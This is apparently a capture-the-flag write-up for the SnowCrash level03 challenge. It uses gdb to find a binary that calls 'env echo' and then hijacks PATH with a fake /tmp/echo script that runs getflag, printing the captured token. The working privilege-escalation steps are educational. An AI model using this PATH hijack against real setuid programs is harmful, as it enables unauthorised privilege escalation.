__
We have a binary in the home folder `levle03` where we will use gdb to find out the more information about it
```
level03@SnowCrash:~$ gdb level03

(gdb) disas main
Dump of assembler code for function main:
   0x080484a4 <+0>:     push   %ebp
   0x080484a5 <+1>:     mov    %esp,%ebp
.
.

(gdb) x/s 0x80485e0
0x80485e0:       "/usr/bin/env echo Exploit me"
```
__
As we can see the binary is using the `/usr/bin/env echo` instead of the `/usr/bin/echo`
This gives us the posibility to create a executable `echo` and  put it at the begining of our path
```
level03@SnowCrash:~$ echo "/bin/sh -c 'getflag'" > /tmp/echo

level03@SnowCrash:~$ export PATH=/tmp/:$PATH

level03@SnowCrash:~$ chmod +x /tmp/echo

level03@SnowCrash:~$ ./level03 
Check flag.Here is your token : qi0maab88jeaj46qoumi7maus
```
